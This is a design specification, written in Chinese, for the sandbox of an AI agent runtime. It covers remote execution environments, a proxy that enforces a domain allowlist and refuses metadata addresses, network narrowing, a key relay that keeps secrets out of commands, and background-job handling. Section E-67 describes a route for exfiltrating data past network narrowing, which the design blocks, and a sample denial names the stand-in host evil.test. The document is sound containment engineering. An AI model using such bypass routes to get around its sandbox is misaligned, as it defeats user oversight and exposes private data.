  - 开好以后头一条命令以前试一次接法：让那边打印 `a  b`、`c'd"e`、`$HOME`、一个带换行的词，先按分开的接，不对再按拼成一句的接，记住对的那种。两种都不对：`Unavailable`，`could not run a test command through exec in environments/devbox.toml: <它的错误第一行>`。每种最多等 30 秒。
  - 理由：`docker exec` 只认分开的，`ssh` 会拼成一句，直接接上去总有一家要散。密钥放命令行上，同一台机器谁 `ps` 都看得到。`dd bs=1` 一个字节一个字节读，不会多吃命令的输入；10 万字节的头约 0.15 秒（本机量的）。
- E-223 **断了线就是说不清。** 退出码从标准错误的末行认，这一行不给模型看，不信前缀自己的退出码：有的命令行只会回 0 和 1。三种结果分开：没等到 `+` 就断了，是平常的出错，`could not reach devbox: <前缀的错误第一行>; nothing ran`，再来一次没事；等到了 `+`、没见到末行，是 `EnvError::Lost`，`bash`（P15-E20）和包的 `run` 工具（`base.md` B-97）记成结果不明，话是 `[devbox] the connection was lost while this ran, so it may or may not have finished. Check before you run it again.`，主程序不自己重跑；见到末行的照那个退出码。理由：断线当成失败，`git push`、部署会做两遍；连不上也说成说不清，模型每次都要白查一遍。
- E-224 **停和收拾。** 取消、超时：按 E-102 固定远端同一实例及进程组后另发一条 `kill -KILL -<进程组>`，3 秒还没停就 `close`，下一条命令重开，照 E-45 说一句；没写 `close` 的，结果照给，记 `leak`（E-105）。`Env::close` 先停后台进程，再跑 `close`，最多 60 秒。每用一台（没写 `open` 的也算），**先**写 `work/box/<实例>-<序号>.env.json`：`{v, env, name, id, opened}`（`replace_file`；`id` 等 `open` 答了再补），关好了才删。主程序被强杀：看门进程只管本机那一头，那边由 `env::sweep`（E-101）收：读到主人死了的那份，发信号和跑 `close` 各自须在远端核对并固定原目标，不能只用记录目录里的组号或重用的机器名，无法确认的那项不执行；一次最多等 10 秒，不成留着下一轮再试。写了 `open` 而 `id` 还空着的、`environments/` 里那个文件已经没了的，收不了：`doctor` 写 `devbox may still be running oa-b3f1c2d4-1; close it there`，7 天后删掉这份提示记录。E-105 的独立登记从启动前另存，含追查和收尾所需的最少实例标识，未核清时保留并继续告警，直至确认失去写能力且运行器持久接收，删提示不解锁。钥匙用 `BoxConfig.data` 下面那份 `Vault` 现取。理由：别人家的机器按分钟收钱，漏一台没人知道。
- E-225 **做不到的照实说，不悄悄放宽。** 造的时候比：要的网络不在 `net` 里，`devbox cannot turn the network off; use env = "sandbox", or add "off" to net in environments/devbox.toml if that machine really does it`（名单换成 `limit the network to a list`、`"only"`；Windows 上这一条里的 `sandbox` 照 E-19 换）；写了上限、`can` 里没有，照 E-92 报，缺的写 `environments/devbox.toml does not say it can`，办法写 `add "memory" to can there if that machine really does it`。中途收紧（E-66）：`net` 里有那一档的，`close` 再 `open`，后台进程没了照 E-45 说一句；没有的，或者没写 `open` 的，这个会话以后每条命令都答 `blocked: run a command in devbox | rule: this session must not reach the network and devbox cannot do that | to allow: start a new session with env = "sandbox"`。`keys`、`ExecSpec.keys` 不支持，报 `devbox cannot use the key relay on this machine; use env = "sandbox"`；按命令断网、加网址做不到，和 `container` 一样答（E-185）。`caps()`：`writes` 看 `can` 里有没有 `isolate`，没有就当没有隔离，命令照 `act.md` P-7 问你；`net_only net_off limits keeps` 照文件；`hides` 假；`jobs outside` 真；`heavy ssh_agent` 假。`note` 写在哪台上、哪几样没有。`outside: true` 和点过头的隔离外程序照旧在本机跑。理由：写着断网、其实通着，比不给用更糟。
- E-226 **`files = "same"` 先核一次。** 试接法那次，主程序在根目录建一个空文件 `.oa-<随机数>`，那边看得到才算数，马上删；名字先记进 `.env.json`，断电由 `sweep` 删。看不到：`Unavailable`，`devbox does not see <根目录>: files = "same" means the same folder at the same path; mount it there, or use [remote.<name>] to run openagent on that machine`。`ro`、`rw` 里那边没有的目录不算错，写进 `note`：`not there in devbox: ~/.open-agent/packs/web/1.2.0`。读写文件的工具都在本机这份上做，规则和 `container` 一样（没挂的算 `Hide`，E-43），写照 E-9 没有帮手的那种写法。命令里看得到根目录里藏起来的东西，`note` 照实说。理由：写错成 `same`，它在那边改了一天，你这边一个字都没有。**那边看不到这个目录的，1.5 不接**：能装程序的机器装上 openagent，写 `[remote.<名>]`。要由主程序来回对文件时，口子在 `files`：多收一个值，另写一个包着 `Env` 的文件，命令以前送、返回以前取；E-222 到 E-225 的送命令、断线、收拾，和上面各层都不用改。
  - Windows 上路径照 E-42 换：本机的 `C:\a` 在那边是 `/c/a`，和容器用同一个函数（`container_cli.rs` 的 `inside`）。`cd` 的目录、核对用的空文件、`{{root}}`、上面两句话里的目录都写换好的；`open` 收到的 JSON 里照旧是本机写法，由它挂到 `/c/a`。理由：Linux 那边没有 `C:\a` 这种路径，照“路径也一样”去核，一台都用不了。
- E-227 **`doctor` 和挑环境只试便宜的。** `BoxConfig.files` 里的和自带三种一起探（E-110、E-170）：没写 `open` 的真跑一次 `true`，3 秒；写了 `open` 的只看程序在不在，`note` 写 `starts on first use; not tried`。不行的 `what` 是前缀的错误第一行，`fix` 是 `check exec in environments/devbox.toml`。所以 `env = ["devbox", "sandbox"]`，ssh 连不上时会用 `sandbox`，并照 E-106 说一声。理由：开一台云机器要钱、要几十秒，看一眼 `doctor` 不该付这个。

**为什么**：同一把尺子：它包成现成的 `Env`，过 `run_env_suite`（P15-D30），上面各层不知道它是文件写的。Rust 的口子 `Extra::env` 照留，嵌进别的程序、要自己管文件的用它。没选“自己定一套双向协议”：各家命令行都得再包一层。各家的命令行：E2B `sandbox exec`（https://e2b.dev/docs/cli/exec-command ）、Vercel（https://vercel.com/docs/sandbox/cli-reference ）、Docker（https://docs.docker.com/reference/cli/sbx/exec/ ）、Daytona 用 ssh（https://www.daytona.io/docs/en/ssh-access ）。

**现有代码**：没有；记进程组、按组杀、挑 shell 三段在批 1 就放进 `far.rs`（P15-E10），容器先用。**套用还是自己写**：自己写，约 330 行。

**怎么测**（`os_env_file.rs`、`os_container_env_file.rs`；两个假前缀 `tests/data/env/split.sh`、`joined.sh`，一个像 docker，一个像 ssh）：正常 `both_ways_to_join_a_command`、`opens_once_and_closes`；出错 `a_dropped_line_is_not_a_failure`、`environment_never_loosens_quietly`；断电 `machine_left_by_a_killed_host_is_closed`；不许误伤 `two_line_file_is_enough`。

## 8 网络：通、名单、断 {#box-8}

**做完是什么样**：平衡档不管网络。谨慎档只能连名单里的域名，连别的会告诉你怎么放行。

### 8.1 名单和代理 {#box-8-1}

**怎么做**

```rust
// agent-std/src/env/proxy.rs
pub struct Proxy { /* macOS 听 127.0.0.1 随机端口，Linux 听会话临时目录里的 socket */ }
impl Proxy { pub async fn start(net: watch::Receiver<Net>, own_ports: Vec<u16> /* 我们自己的控制口，不许连 */, socket: Option<PathBuf> /* Linux 听的文件；空 = 听 127.0.0.1 */) -> Result<Proxy, EnvError>;
             pub fn env(&self) -> Vec<(String, String)>;      // HTTP_PROXY 这些变量，带口令
             pub fn take_denied(&self) -> Vec<Denied>; }      // 上一条命令期间被拒的
```

- E-60 名单一项的写法：`crates.io`（只这一个）、`*.crates.io`（它的下级，不含它自己）、`example.com:8443`（指定端口）。不写端口就是 443。全小写，去掉末尾的点，按点分段比。空名单等于断网。
- E-61 代理只收 `CONNECT`。顺序：请求头不超过 16 KiB（超了回 431）、10 秒内收完（没收完回 408）→ 查口令，不对回 407 → 对名单 → 解析域名 → 每个地址过第 16 节的地址表，云元数据（照 E-151）和我们自己的端口拒 → 只连刚解析出的地址，不再解析第二次（连不上回 502）→ 回 200。每个会话最多 256 条连接，多的排队。
- E-62 连上后看第一个包：是 TLS 就取里面的主机名，和 `CONNECT` 写的不同就断开；没带主机名的，`CONNECT` 写的是 IP、或名单里明写了端口的才放；不是 TLS，也只有名单里明写了端口的才放。不拆开加密内容。
- E-63 名单外的、明文 `http://` 的，代理回 403。命令跑完，环境在输出末尾加一行（明文的办法写 `use https`） `blocked: connect <host>:<port> | rule: network list | to allow: run it again with "hosts": ["<host>"]`（端口不是 443 就写 `"<host>:<port>"`，只解除名单限制。目标为 E-151 仍拦的字面元数据地址时，保留 `network list` 原因，最后一段改为 `metadata address restricted`，不要承诺加名单就能通。判定不为名单外的名字预查 DNS）。`bash` 带 `hosts` 再跑，`act` 问一次“新网址”；批了，这一条命令的名单里临时多这几个。
- E-64 本机回环在三种网络下都通。Linux 的名单、断网档每条命令各有一个回环，**连不到另一条命令起的服务**；要连就写在同一条命令里，或者起它时带 `outside: true`，或用容器。`caps().note` 会说。
- E-65 你的电脑本来就经代理上网（`net::guard::upstream` 给的是 `http://…`，`base.md` B-293）：我们的代理再连它，域名照查，地址由它解析。只有 `socks5://` 时报 `Unavailable`：`the network list needs an http:// upstream proxy; HTTPS_PROXY is socks5`。
- 传给命令的变量：`HTTP_PROXY HTTPS_PROXY ALL_PROXY` 和小写的三个，`NO_PROXY=localhost,127.0.0.1,::1`，`NODE_USE_ENV_PROXY=1`。
- 口令是 24 字节随机数，每会话一个，用 `subtle` 比。

**为什么**：不拆加密内容，就不用往每个工具里塞根证书；代价是挡不住“同一个网站下的另一个账号”，所以名单不默认放 `github.com` 这类能上传的大站。没做“连接卡住等人批”：没人在时会挂死。Codex 拒 `198.18.0.0/15`，我们放：代理软件常把域名都解析成这一段的假地址（mihomo 的例子，https://wiki.metacubex.one/en/config/dns/ ）。

测试里换解析器、地址、上级代理，用 `guard.rs` 的三个 `seam!`（`P15-E12` 的说明）：代理多半由环境自己造，构造函数够不着。**套用还是自己写**：看主机名用 `rustls::server::Acceptor`；代理自己写约 380 行。没有合适的库，见 `Rust选型/box.md`。

**怎么测**：正常 `proxy_allows_listed_host`；出错 `proxy_wildcard_not_apex`、`proxy_rebinding`（第二次解析换地址）、`proxy_v6_wrapped_metadata_refused`、`proxy_sni_mismatch_closed`、`proxy_no_password_407`；断电 `proxy_gone_command_fails_closed`；不许误伤 `proxy_fake_ip_range_ok`、`careful_local_test_server_ok`。

### 8.2 收紧 {#box-8-2}

**做完是什么样**：会话中途能从“通”变“名单”再变“断”，不能反过来。

**怎么做**

- E-185 **这一条命令断网**：`ExecSpec.narrow` 的 `net` 是 `Off`，`sandbox` 只给它换成断网的参数，会话别的命令照旧；`container` 做不到按命令断，照会话的网络跑，`caps().note` 里写一句；`local` 不管。官方包里只读文件的四个工具 `doc_read doc_check data_check media_file` 都写 `net = "off"`（`base.md` B-97）。理由：陌生的 PDF、表格最怕的是解析器被钻空子往外连，而解析本来就用不着网；装包、拉数据的 `python`、`bash` 不受影响。
- E-216 **一条命令只拿到清单写的**（`ExecSpec.narrow`，谁填看 `base.md` B-295）。只会比会话窄，两样都是空的就照会话。`caps().narrows: Narrows { net_off, list, files }` 说真做到了哪几样：第 1 批只有 `sandbox` 的 `net_off` 是真的。
  - `sandbox`：断网照 E-185。名单：会话是通的也起代理，`Proxy::for_pack(&self, sites: &[String]) -> (Vec<(String, String)>, Pass)` 另发一个口令，带它的只通「会话准的、名单里又有的」；被拒的，末尾那一行写成 `blocked: connect evil.test:443 | rule: pack "q" may only reach ok.test ([permissions] net in its pack.toml) | to allow: add "evil.test" there, then run openagent pack enable q --accept-changes`，不写 `hosts` 那条路。文件照 E-217。
  - `container`：一条命令收不窄，`for_place` 给这个包另起一个同样的容器（E-166 的办法，用会话的镜像）：断网的带 `--network none`，只挂根目录、包目录、它的数据区和清单里的文件；名单做不到，照会话的网络，`note` 写明。没比会话窄的包，还在会话的容器里跑。
  - `local`：不管，三样都答假。
  - 断电：每次起命令现拼，没有自己的状态；多起的容器照 E-102 收。
- E-66 `narrow(net)`：顺序是 `Open` 到 `Only` 到 `Off`；`Only` 到 `Only` 必须是子集。反方向报 `the network can only be narrowed`。从下一条命令起生效，正在跑的不动。调它的人先把收紧写进日志再调（`act.md` 6.3）：断在中间，重开只会更严。重开会话时先照开始时的 `want.net` 造，再照日志里记的收紧一次，然后才跑命令；所以中途收到名单的容器（E-68）也重开得起来。
  - 凭证标记生效前，先暂停相关新调用，按 `act.md` 第 6.2 节限制网络，隔离能接触这些材料的旧进程、共享文件、回环服务和已建连接。不能隔离就拒绝交付或执行。重开缺少收紧记录也先按标记补齐。单次批准不改会话名单，不能放宽 `Only` 或 `Off`。E-185、`outside`、容器、无隔离或上级代理受限时，照实际能力判，只有提示不能放行。脚本目的地不可见就限在能强制执行的范围内，不能先试连。
- E-67 收紧（网络，或 E-164 又藏了东西）以前起的后台进程符合 E-66 时继续跑，但不许再给它写输入：`blocked: write to <job> | rule: this session was narrowed after it started | to allow: stop it and start it again`。
- E-68 容器：收到 `Off` 或 `Only`，都断开容器的网络（`docker network disconnect -f`）；断不了的引擎就删掉容器，用 `--network none` 重建。`caps().net` 从此答“断”。

**为什么**：E-67 堵一个绕法：先开一个能上网的解释器，读到私人数据后再写给它。不直接杀：正常开发中也会收紧。

**怎么测**：正常 `narrow_applies_next_command`、`one_command_can_be_cut_off_the_net`；出错 `narrow_cannot_widen`、`undeclared_net_means_offline`、`listed_sites_only_for_that_pack`；断电 `reopen_after_narrow`；不许误伤 `narrow_keeps_dev_server_running`。

## 9 密钥怎么给到命令 {#box-9}

**做完是什么样**：默认一把钥匙都不进隔离。要用钥匙的命令走本机转发口，由主程序加上。

**怎么做**：三条路，从好到差。

1. 连接、网页工具、远程 MCP 在主程序里跑，钥匙加在请求上。这是默认。
2. **转发口**。`EnvWant.keys` 里写明，命令拿到的是本机网址和一个假口令：

```rust
pub struct KeyRoute { pub name: String, pub to: String,               // 例如 "https://api.openai.com"
    pub header: String, pub prefix: String, pub key: KeyRef,          // 例如 authorization、"Bearer "
    pub url_env: String, pub token_env: Option<String> }              // 放进哪个变量，例如 OPENAI_BASE_URL
```

3. 真放进环境变量，只有明写了才有：`EnvWant.secrets` 给整个会话（流程、角色、连接里写的），`ExecSpec.secrets` 只给这一条命令（你中途给的钥匙，`act.md` P-69）。

- E-182 `ExecSpec.keys: Vec<KeyRoute>`：只给这一条命令的转发口。你在别的项目里存过的钥匙，命令拿到的就是它（`act.md` P-69）：变量里是假口令，只发往那把钥匙绑定的主机。`header` 写空 = 假口令在哪个请求头里，就在那里原地换成真值。理由：同名的钥匙谁都能开口要，真值不该跨项目直接给；存的时候又不知道那个程序用哪个头。

- E-70 转发口收 `http://127.0.0.1:<端口>/k/<name>/<路径>`。假口令不对回 401。去掉请求里原来的同名头，换上真的，发往 `to` 拼上路径。`to` 必须是 `https`，或你配置里写明的本机地址，或运行器自己开的工具口（`connect.md` C-149）。跳转不跟，原样交回。正文边收边转。连 `to` 时用系统的证书名单；主程序的环境里设了 `SSL_CERT_FILE`，再加上那个文件里的证书，三个系统一样，会话里的命令改不了它。理由：公司内网常用自己签的证书，不认的话，命令直接连得上，走转发口反而连不上。
- E-71 钥匙在每次转发、每次起进程的那一刻才取，用完丢掉；从哪一份取，开环境时用 `Secrets::scoped(EnvSpec.session)` 问一次（`base.md` B-94）；不进 `Debug`、日志、错误文字。取不到报 `could not read the key for <name>: <KeyRef 的名字>`。
- E-72 断网、名单档也能用：外部 agent 在断网的隔离里照样能调模型。Linux 上由 `__box-exec` 把端口接进去。容器里只在引擎是 docker、网络是“通”时支持：建容器加 `--add-host host.docker.internal:host-gateway`，网址用这个名字，Linux 上转发口另外监听 docker 网桥的网关地址。别的情况报 `Unavailable`，说改用 `sandbox`（Windows 上照 E-19 换）。
- E-73 走第 3 条路时，写一条 `Custom{owner="bash", kind="secret_env"}`，只有变量名和给了谁；整个会话都带的（`want.secrets`）只在第一条命令上报一次。输出里出现那个值，由 `base` 统一换成 `[secret:名字]`（`base.md` 第 8 节），这里不另换。

**为什么**：条目要求真密钥不进隔离；`secrets` 留着，是因为有些程序不认自定义网址。没选“拆开加密流量再换掉假钥匙”：要给每个工具装根证书。

**现有代码**：`KeyRef` 归 base。**套用还是自己写**：发请求用现有 `reqwest`；收请求自己写约 260 行，只支持 HTTP/1.1、一条连接一个请求，不为它把 `axum` 带进 `agent-std`。

**怎么测**：正常 `key_route_adds_header`、`key_route_streams_body`；`other_project_gets_a_stand_in`；出错 `key_not_in_child_env`、`key_other_session_token_401`、`exec_secret_only_for_one_command`；断电 `key_source_removed_next_call_fails`；不许误伤 `key_route_works_when_network_off`、`same_project_asks_nothing`。

## 10 后台进程 {#box-10}

**做完是什么样**：`bash` 带 `background: true` 返回一个编号；进程退出时原来的会话自动收到一条消息；会话关了它就停。

**怎么做**

```rust
pub struct JobId(pub String);                                   // "j<实例前四位>-<序号>"，例如 jb3f1-2
pub enum JobOp { Read { wait_ms: u64, until_exit: bool, peek: bool }, Write { bytes: Vec<u8>, eof: bool }, Stop { grace_ms: u64 } }
pub struct JobState { pub id: JobId, pub owner: String /* 哪个任务的 */, pub command: String, pub status: JobStatus, pub ran_ms: u64, pub out: Vec<u8>, pub dropped: u64, pub notes: Vec<(&'static str, Json)> }
pub enum JobStatus { Running, Exited { code: Option<i32> }, Stopped }
```

- E-80 三个环境共用一张表。`Env::jobs()` 列本会话的，`env::jobs_of(<任务>)` 列一个任务的（按 `EnvWant.owner`，验收用）。每个后台进程一套隔离、一个进程组。平衡档网络不隔开，别的命令能访问它的端口。
- E-81 每个留最后 1 MiB 输出，更早的丢掉并记字节数。`Read` 从上次读到的地方接着给，`peek` 不移动位置。一个会话最多 64 个，再起报 `too many background processes (64); stop one with the process tool`。
- E-82 起了以后先等 1 秒：这 1 秒内退出，就当普通命令直接报结果（端口被占当场看到）。这 1 秒里被取消，就停掉它，不留后台进程。没退出，返回 `started <编号>; you will get a message when it exits; use the process tool to read, write or stop it` 加这 1 秒的输出。
  - 工具说明 `prompts/tools/bash.md` 跟着改两处：`Pass answers as arguments.` 后面接 ` Or start the program in the background and write to its input with the process tool.`（`base.md` B-222）；讲“命令结束时它起的进程都会停”那条，后一句 `Do not start servers that must keep running.` 换成 `For a server that must keep running, call this tool with "background": true.`。
- E-83 退出时，`bash` 工具留下的等待任务先经 `ctx.rt.send` 给原会话（`ctx.home`，`base.md` B-261）发一条，来源 `External{source:"background process <编号>"}`，去重编号 `job:<编号>:exit`：`background process <编号> exited with code <n> after <秒> s: <命令前 200 字符>`，换行后是最后 2000 个字符；落了盘再写退出的记录，断在中间不会悄悄丢。自己停掉的不发；会话关闭时停掉的，当时也不发，要不要在下次打开时说，看 E-173。起、停、退出各写一条 `Custom{owner="bash", kind="job"}`，都由它写。
- E-173 小扩展 `jobs`（`ext/jobs.rs`）：会话打开时从 `AssembleCtx.log`（`base.md` B-175）里找起过、没有结尾记录、也没有退出消息的，在下一轮开头各补一句 `background process <编号> is gone: openagent restarted; start it again if you still need it`，不为它单开一轮。日志里已经有这一句的不再补。
  - 会话不是你关的（总停；24 小时没人理，`runner.md` R-195），日志里有一条 `Custom{owner:"session", kind:"stopped"}`：它后面你说第一句话的那一轮（停在批准上的步骤，是批准送到以后头一次问模型时），开头补一句 `[session] ` 加它的 `text`，同样只补一次。理由：不说，它会以为开发服务器还开着，接着去连。
- E-84 停：先发中断信号（Ctrl-C），等 `grace_ms`（默认 2000），再整组强杀。Linux 上信号要发给 `bwrap` 下面的进程：从 `/proc/<pid>/task/<pid>/children` 往下找；写了上限的多一层外层帮手（E-190），先找到 `bwrap` 再往下。Windows 直接强杀。
- E-85 重启后编号作废，查它得到 `no such background process: <编号> (they do not survive a restart)`。
- `process` 工具：`action`（`list` `read` `write` `stop`）、`id`、`input`、`eof`、`wait`（秒，0 到 600，默认 0）、`until`（`output` 默认，或 `exit`）。`list` 一个一行：编号、`running` 或 `exited with code 3`、跑了几秒、命令前 80 个字符；没有就是 `no background processes`。`wait` 出了范围报 `wait must be between 0 and 600`。`list`、`read` 可并行；`write`、`stop` 独占。一次性运行没有下一轮收消息，所以说明里写：`if you need the result before you finish, read it with "until": "exit"`。

**为什么**：叫醒走现成的“给会话发消息”。没做“重启后接管旧进程”：和“强杀后不留残余”正好相反。

**现有代码**：发消息 `crates/agent-runtime/src/handles.rs:558`；整组杀 `crates/agent-std/src/env/os_spawn.rs:22`。

**怎么测**：正常 `job_exit_wakes_session`；出错 `job_early_exit_inline`；断电 `os_job_gone_after_host_kill`、`lost_job_is_reported_once_after_reopen`；不许误伤 `job_server_reachable`、`job_noisy_server_does_not_block`、`sixty_four_jobs_ok`、`jobs_of_other_task_not_listed`。

## 11 bash 加固 {#box-11}

**做完是什么样**：超时、输出照一期；多三个参数；失败时告诉模型下一步怎么走。

**怎么做**：`bash` 加三个可省的参数：`background`（真假）、`outside`（真假）、`hosts`（字符串数组），可以同时写；有 `outside` 时 `hosts` 没有作用。

- E-90 `outside: true`：这一条在本机直接跑，不进隔离，`container` 里也一样。`act` 看到 `ExecSpec.outside` 就按“跑出隔离”问，批准绑定这条命令的原文。`local` 里它没有作用。
- E-91 在 `sandbox`、`container` 里，退出码不是 0，输出里有 `Operation not permitted`、`Permission denied`、`Read-only file system`、`EPERM`、`EACCES`、`EROFS` 之一时，末尾加一行，一个会话最多 3 次。`Permission denied (publickey` 单算：有 ssh-agent（`caps().ssh_agent`）不提示，那是 ssh 没登录上；没有就用第三句，`<名>` 是环境的名字：
  - `[sandbox] only the workspace, /tmp and tool caches are writable here, and key folders are hidden. Install Python packages into a virtualenv in the workspace. If this command really needs more, run it again with "outside": true; the user may be asked.`
  - `[container] you are not root here; only the workspace, $HOME and /tmp are writable. System packages belong in the environment's setup commands.`
  - `[<名>] private keys are hidden and no ssh-agent with a key is available here; use https, or outside: true`
- （第 2A 批）`sandbox` 里，和 Windows 的 `local` 里，命令的第一个词在 `known_cli.toml` 里、写着会在后台留进程（`base.md` B-263、B-264），这个会话又没给它点过头：跑完加一行 `[sandbox] playwright-cli keeps a process running between commands, and this sandbox stops it when a command ends. Ask the user to run: openagent pack add npm:@playwright/cli`；Windows 上没有隔离，可命令一完，作业对象把后台的也收了（E-104），写 `[local] playwright-cli keeps a process running between commands, and on Windows it is stopped when a command ends. Ask the user to run: openagent pack add npm:@playwright/cli`（别的系统的 `local` 里它留得住，不写）。不看退出码：第一条命令多半说成功，下一条才说没打开。别的会留后台的程序不在名单里，工具说明里已经写了用 `background`。
- E-187 **挡住的是哪个程序，就说哪个。** 退出码不是 0，命令里拆得出（`act.md` P-13）下面这些程序，它要的那一处在这台机器上真的有、又被藏着，就换成这一句（不看输出里写什么，也占 E-91 的 3 次）：`docker` `docker-compose` `podman`（控制口）、`aws` `gcloud` `az` `terraform`（E-14 的登录目录）、`git commit` `git tag` 而配置里开了 GPG 签名（`~/.gnupg`）。命令里没点名、输出里却有“没找到登录”那句话的，照同样两样看，对得上也换：`Unable to locate credentials`（boto3）看 `~/.aws`，`Your default credentials were not found`（google-auth）看 `~/.config/gcloud`，`failed to retrieve a token from the included credentials`（azure-identity）看 `~/.azure`，话里的名字写 `aws`、`gcloud`、`az`。理由：`python3 report.py` 里用了 boto3，命令上看不出它要 `aws`；不说，模型会去重装库、叫你重新登录。Linux 上那个程序是 `snap` 装的（E-229），也换成这一句，中间写 `it was installed with snap, which cannot start in this sandbox`。话是 `[sandbox] docker is probably fine: this sandbox hides what it needs (~/.docker/run/). Run the command again with "outside": true; the user is asked once.`，程序名和路径照实际的写。E-91 的六个词另外不分大小写：Go 写的程序都用小写。
- E-92 **限不住就不开工，不假装限了。** 写了上限（`base.md` B-229），选中的环境又限不住其中哪一样（问 `caps().limits`；没探过的当限不住），工厂报 `Unavailable`：`cannot limit <限不住的几样> in <环境名>: <what> | to allow: <fix>, set env = "container", or remove <limits_from 记的，没记写键名>`，几样之间用 `, ` 隔开，没有 `fix` 就不写那一段。`what`、`fix` 是 E-192 那张表的；没探过的 `what` 是 `this system was not checked`；`local` 四样都限不住，`what` 是 `local runs commands without a sandbox`。例如 `cannot limit memory in sandbox: macOS has no way to limit one command | to allow: set env = "container", or remove env.memory`。理由：以为限了其实没限，会把整台机器拖死。
- E-93 环境变量：一期的白名单，加 E-11、E-13 用到的变量和 `JAVA_HOME`、`NVM_DIR`、`GOPATH`、`PNPM_HOME`；不加的话，改过 `$CARGO_HOME` 的人编译不了。三个环境都给 `OPENAGENT_SESSION=<会话>`（`openagent undo` 靠它认出是谁在撤）、`GIT_TERMINAL_PROMPT=0`（E-175）。Windows 的 `local` 也显式给 E-21 的每会话 `TMPDIR`。`sandbox` 里再给 `TMPDIR`、`TMUX_TMPDIR`、`OPENAGENT_SANDBOX=1`、`SSH_AUTH_SOCK`（E-16）；容器给什么看 E-44。
- E-174 Linux 上内存不够时，先死的是命令，不是主程序：帮手把自己的 `/proc/self/oom_score_adj` 调到 500；`local` 起完进程，由主程序写 `/proc/<进程号>/oom_score_adj`，后面起的子进程都跟着。原来更高的不动，写不进就算了。理由：不然一条吃内存的编译会让系统把 Gateway 一起停掉。
- E-184 主程序把能同时打开的文件数提上去以后（`gateway.md` S-131），你的命令照旧用原来的数。`env::keep_files(first, now)` 进程里记一次；`env::files()` 读，没记过是 `None`。`local`、`sandbox` 起 shell 命令时，记过就在包装的最前面加 `ulimit -S -n <first> 2>/dev/null;`，没记过一个字不加；`container` 不加，里面的数由引擎定。理由：全仓库不许 `unsafe`，不能在起进程前改；有的老程序见到大数会变慢或出错。
- E-175 Unix 上每个进程开自己的会话（`setsid`；进程组编号仍等于进程号，整组杀不变）。要读终端的程序（`sudo`、`ssh` 问口令、`git` 问密码）马上报错，不会停在那里等到超时。理由：只换进程组的话，它还连着你的终端，一读就被系统挂起。Windows 上起子进程一律带 `CREATE_NO_WINDOW`：开机服务拉起的 Gateway 没有控制台，不带的话每条命令都会闪一个黑窗、抢走焦点。要窗口的图形程序不受影响。
- E-94 查依赖：`env::missing(env, &["python3","uv"]) -> Vec<String>`，在那个环境里跑 `command -v`。`EnvWant.needs` 里的，第一次跑命令前查一遍，缺了报 `missing in <环境名>: uv; install it, or set an image that has it`。
- 不做命令黑名单（《01》第 9 节）。危险的后果由写、读、网络、外发四处管。

**为什么**：macOS 上 `sandbox` 限不了内存：没有可靠的办法，按进程限会弄坏 Node、Java 这种先占一大块地址的程序。**现有代码**：`crates/agent-std/src/tools/bash.rs:132` 的参数检查加三个名字；说明文字归 base 改。

**怎么测**：正常 `bash_outside_runs_on_host`、`session_id_in_every_env`；`helper_raises_its_own_oom_score`、`shell_gets_the_old_file_limit`、`os_windows_commands_open_no_window`；出错 `bash_hint_after_eperm`、`bash_hint_when_no_ssh_agent`、`os_tty_read_fails_at_once`、`missing_program_named`；断电不涉及；不许误伤 `bash_hint_not_on_plain_test_failure`、`bash_old_args_unchanged`、`custom_cargo_home_works`。

## 12 生命周期：租约、强杀不残留、清理 {#box-12}

**做完是什么样**：正常结束、取消、被强杀，都不留进程、容器、挂载、临时目录。

```rust
pub async fn sweep(cfg: &BoxConfig) -> Swept;               // 对外都叫 env::…
pub struct Swept { pub waiting: Option<String> /* 容器引擎没答话、没开：那句原因 */ }
pub async fn ssh_agent(cfg: &BoxConfig) -> SshAgent;        // E-176
pub struct SshAgent { pub socket: Option<PathBuf>, pub locked: Vec<PathBuf> /* 有口令、没加上的私钥 */ }
pub mod reap { pub fn add(pgid: i32); pub fn remove(pgid: i32); pub async fn stop(pgid: i32, grace_ms: u64); pub fn give_up(session: &SessionId); }
pub fn keep_files(first: u64, now: u64);                    // E-184：原来能同时打开几个文件、现在几个
pub fn files() -> Option<(u64, u64)>;
```

### 12.1 租约 {#box-12-1}

- E-100 每个 openagent 进程第一次起命令以前（只聊天的什么都不留），取一个随机实例号，用 `File::try_lock` 一直占着 `~/.open-agent/work/box/<实例>.lock`。先建临时名、占住、再改成正式名，免得还没占就被当成死的。文件里写进程号和用过的引擎（建容器以前先写）。临时目录、容器标签都带实例号。
- E-101 清理 `env::sweep(&BoxConfig)`，不收会话名单，靠锁判断：拿得到别人的锁，只说明原宿主不再持锁。按 E-102 核目标再清，E-105 未核清的独立登记和仍在使用的目录保留；对已核属该宿主的容器执行删除（按标签；苹果的 `container` 用 `list --all --label`，docker、podman 用 `ps -a --filter label=`）、临时目录、它留下的 `work/box/<实例>-*.limits`（E-191）、没关掉的环境（`<实例>-*.env.json`，E-224），最后删锁文件。没写过引擎的不去调 `docker`。先清临时目录；引擎 10 秒不答、或者马上回说连不上的，先过，锁文件留着，`waiting` 写原因（`docker is not responding`、`docker is not running: <第一行报错>`）：调的人让用容器的步骤先排着，别的照跑，过 60 秒再调，清完了再放（`runner.md` R-85）。时机：占到自己的锁以后在后台做一次；Gateway 启动时和每 10 分钟；`openagent doctor --fix`。7 天没用的 `work/base`、`work/setup`，和 E-49 说的没人开的家目录，也在这时删。环境镜像每用一次就碰一下 `work/images/<标签最后那 16 位>` 这个空文件，30 天没碰过的连镜像一起删，用 `[env.container] engine`，没写就用第一个能用的引擎；别的容器还占着、删不掉就跳过，下次再试。

锁在进程死掉时自动放开，不用“续租”，机器睡一觉也不会把活的当成死的。

### 12.2 主程序被强杀 {#box-12-2}

